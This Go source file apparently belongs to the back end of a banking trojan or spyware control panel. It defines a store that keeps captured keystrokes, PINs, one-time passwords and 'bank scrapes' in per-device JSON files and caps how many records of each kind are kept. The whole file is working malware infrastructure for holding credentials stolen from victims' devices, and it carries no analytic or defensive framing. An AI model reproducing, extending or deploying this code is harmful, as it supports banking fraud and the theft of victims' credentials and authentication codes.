package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"sync"
)

const (
	maxKeylogPersist     = 1000
	maxPinsPersist       = 100
	maxOtpsPersist       = 200
	maxBankScrapePersist = 100
)

// GrabStore persists keylog, pins, OTPs, and bank scrapes per device to disk.
// Each kind is stored in data/<kind>_<uid>.json.
// Save calls are async (goroutine + per-kind mutex) so they never block hub.mu.
type GrabStore struct {
	mus sync.Map // "uid/kind" -> *sync.Mutex
}

func NewGrabStore() *GrabStore { return &GrabStore{} }

// DeleteDevice removes all persisted data for the given uid.
func (g *GrabStore) DeleteDevice(uid string) {
	for _, kind := range []string{"keylog", "pins", "otps", "banksc"} {
		mu := g.mu(uid, kind)
		mu.Lock()
		_ = os.Remove(grabFilePath(uid, kind))
		mu.Unlock()
	}
}

func (g *GrabStore) mu(uid, kind string) *sync.Mutex {
	v, _ := g.mus.LoadOrStore(uid+"/"+kind, &sync.Mutex{})
	return v.(*sync.Mutex)
}

func grabFilePath(uid, kind string) string {
	return filepath.Join("data", kind+"_"+uid+".json")
}

func writeGrabJSON(path string, v any) {
	data, err := json.Marshal(v)
	if err != nil {
		return
	}
	tmp := path + ".tmp"
	if os.WriteFile(tmp, data, 0644) != nil {
		return
	}
	_ = os.Rename(tmp, path)
}

// Keylog ----------------------------------------------------------------

func (g *GrabStore) LoadKeylog(uid string) []KeylogRecord {
	mu := g.mu(uid, "keylog")
	mu.Lock()
	defer mu.Unlock()
	data, err := os.ReadFile(grabFilePath(uid, "keylog"))
	if err != nil {
		return nil
	}
	var out []KeylogRecord
	_ = json.Unmarshal(data, &out)
	return out
}

func (g *GrabStore) SaveKeylog(uid string, recs []KeylogRecord) {
	cp := make([]KeylogRecord, len(recs))
	copy(cp, recs)
	go func() {
		mu := g.mu(uid, "keylog")
		mu.Lock()
		defer mu.Unlock()
		if len(cp) > maxKeylogPersist {
			cp = cp[:maxKeylogPersist]
		}
		writeGrabJSON(grabFilePath(uid, "keylog"), cp)
	}()
}

// Pins ------------------------------------------------------------------

func (g *GrabStore) LoadPins(uid string) []PinRecord {
	mu := g.mu(uid, "pins")
	mu.Lock()
	defer mu.Unlock()
	data, err := os.ReadFile(grabFilePath(uid, "pins"))
	if err != nil {
		return nil
	}
	var out []PinRecord
	_ = json.Unmarshal(data, &out)
	return out
}

func (g *GrabStore) SavePins(uid string, recs []PinRecord) {
	cp := make([]PinRecord, len(recs))
	copy(cp, recs)
	go func() {
		mu := g.mu(uid, "pins")
		mu.Lock()
		defer mu.Unlock()
		if len(cp) > maxPinsPersist {
			cp = cp[:maxPinsPersist]
		}
		writeGrabJSON(grabFilePath(uid, "pins"), cp)
	}()
}

// OTPs ------------------------------------------------------------------

func (g *GrabStore) LoadOtps(uid string) []OtpRecord {
	mu := g.mu(uid, "otps")
	mu.Lock()
	defer mu.Unlock()
	data, err := os.ReadFile(grabFilePath(uid, "otps"))
	if err != nil {
		return nil
	}
	var out []OtpRecord
	_ = json.Unmarshal(data, &out)
	return out
}

func (g *GrabStore) SaveOtps(uid string, recs []OtpRecord) {
	cp := make([]OtpRecord, len(recs))
	copy(cp, recs)
	go func() {
		mu := g.mu(uid, "otps")
		mu.Lock()
		defer mu.Unlock()
		if len(cp) > maxOtpsPersist {
			cp = cp[:maxOtpsPersist]
		}
		writeGrabJSON(grabFilePath(uid, "otps"), cp)
	}()
}

// BankScrapes -----------------------------------------------------------

func (g *GrabStore) LoadBankScrapes(uid string) []BankScrapeRecord {
	mu := g.mu(uid, "banksc")
	mu.Lock()
	defer mu.Unlock()
	data, err := os.ReadFile(grabFilePath(uid, "banksc"))
	if err != nil {
		return nil
	}
	var out []BankScrapeRecord
	_ = json.Unmarshal(data, &out)
	return out
}

func (g *GrabStore) SaveBankScrapes(uid string, recs []BankScrapeRecord) {
	cp := make([]BankScrapeRecord, len(recs))
	copy(cp, recs)
	go func() {
		mu := g.mu(uid, "banksc")
		mu.Lock()
		defer mu.Unlock()
		if len(cp) > maxBankScrapePersist {
			cp = cp[:maxBankScrapePersist]
		}
		writeGrabJSON(grabFilePath(uid, "banksc"), cp)
	}()
}
